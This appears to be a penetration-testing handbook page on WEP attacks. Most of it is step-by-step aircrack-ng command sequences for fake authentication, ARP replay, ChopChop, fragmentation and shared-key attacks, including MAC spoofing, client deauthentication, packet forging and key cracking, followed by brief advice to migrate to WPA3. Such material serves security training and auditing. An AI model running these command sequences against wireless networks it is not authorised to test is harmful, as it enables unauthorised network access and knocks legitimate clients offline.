---
description: >-
  Common WEP attack patterns and migration guidance for legacy wireless
  networks.
icon: lock-open
---

# Common WEP Attacks

WEP is a legacy wireless protocol with fundamental cryptographic weaknesses.

No WEP configuration provides modern wireless security. Replace WEP with WPA3 whenever possible.

### Common attack patterns

WEP attacks usually collect or generate initialization vectors (IVs).

The following workflows cover fake authentication, ARP replay, ChopChop, fragmentation, and SKA techniques.

### Required information

Record these values before selecting a workflow:

* `BSSID`: the access point MAC address.
* `ESSID`: the wireless network name.
* `channel`: the access point channel.

### Fake authentication

Fake authentication establishes an association before packet injection.

```bash
jordan@parrot:~# airmon-ng start wlan0
jordan@parrot:~# airodump-ng -c <AP_CHANNEL> --bssid <BSSID> -w <CAPTURE_NAME> wlan0mon
jordan@parrot:~# macchanger --show wlan0mon
jordan@parrot:~# aireplay-ng -1 0 -a <BSSID> -h <LOCAL_MAC> -e <ESSID> wlan0mon
jordan@parrot:~# aireplay-ng -2 -p 0841 -c FF:FF:FF:FF:FF:FF -b <BSSID> -h <LOCAL_MAC> wlan0mon
jordan@parrot:~# aircrack-ng -b <BSSID> <CAPTURE_FILE>
```

### ARP replay

ARP replay generates repeated encrypted traffic and increases the IV count.

```bash
jordan@parrot:~# airmon-ng start wlan0
jordan@parrot:~# airodump-ng -c <AP_CHANNEL> --bssid <BSSID> -w <CAPTURE_NAME> wlan0mon
jordan@parrot:~# macchanger --show wlan0mon
jordan@parrot:~# aireplay-ng -3 -x 1000 -n 1000 -b <BSSID> -h <LOCAL_MAC> wlan0mon
jordan@parrot:~# aircrack-ng -b <BSSID> <CAPTURE_FILE>
```

### ChopChop

ChopChop recovers keystream information from a captured WEP data frame.

```bash
jordan@parrot:~# airmon-ng start wlan0
jordan@parrot:~# airodump-ng -c <AP_CHANNEL> --bssid <BSSID> -w <CAPTURE_NAME> wlan0mon
jordan@parrot:~# macchanger --show wlan0mon
jordan@parrot:~# aireplay-ng -1 0 -e <ESSID> -a <BSSID> -h <LOCAL_MAC> wlan0mon
jordan@parrot:~# aireplay-ng -4 -b <BSSID> -h <LOCAL_MAC> wlan0mon
jordan@parrot:~# packetforge-ng -0 -a <BSSID> -h <LOCAL_MAC> -k <SOURCE_IP> -l <DESTINATION_IP> -y <XOR_PACKET_FILE> -w <FORGED_PACKET>
jordan@parrot:~# aireplay-ng -2 -r <FORGED_PACKET> wlan0mon
jordan@parrot:~# aircrack-ng <CAPTURE_FILE>
```

### Fragmentation

Fragmentation derives keystream data from fragmented encrypted packets.

```bash
jordan@parrot:~# airmon-ng start wlan0
jordan@parrot:~# airodump-ng -c <AP_CHANNEL> --bssid <BSSID> -w <CAPTURE_NAME> wlan0mon
jordan@parrot:~# macchanger --show wlan0mon
jordan@parrot:~# aireplay-ng -1 0 -e <ESSID> -a <BSSID> -h <LOCAL_MAC> wlan0mon
jordan@parrot:~# aireplay-ng -5 -b <BSSID> -h <LOCAL_MAC> wlan0mon
jordan@parrot:~# packetforge-ng -0 -a <BSSID> -h <LOCAL_MAC> -k <SOURCE_IP> -l <DESTINATION_IP> -y <XOR_PACKET_FILE> -w <FORGED_PACKET>
jordan@parrot:~# aireplay-ng -2 -r <FORGED_PACKET> wlan0mon
jordan@parrot:~# aircrack-ng <CAPTURE_FILE>
```

### Shared Key Authentication (SKA)

Shared Key Authentication exposes material that can support WEP key recovery.

```bash
jordan@parrot:~# airmon-ng start wlan0
jordan@parrot:~# airodump-ng -c <AP_CHANNEL> --bssid <BSSID> -w <CAPTURE_NAME> wlan0mon
jordan@parrot:~# aireplay-ng -0 10 -a <BSSID> -c <CLIENT_MAC> wlan0mon
jordan@parrot:~# ifconfig wlan0mon down
jordan@parrot:~# macchanger --mac <CLIENT_MAC> wlan0mon
jordan@parrot:~# ifconfig wlan0mon up
jordan@parrot:~# aireplay-ng -3 -b <BSSID> -h <SPOOFED_MAC> wlan0mon
jordan@parrot:~# aireplay-ng --deauth 1 -a <BSSID> -h <SPOOFED_MAC> wlan0mon
jordan@parrot:~# aircrack-ng <CAPTURE_FILE>
```

### Remediation

Remove WEP from every access point configuration.

Use WPA3-Personal where supported. Use WPA2-AES only when WPA3 is unavailable.
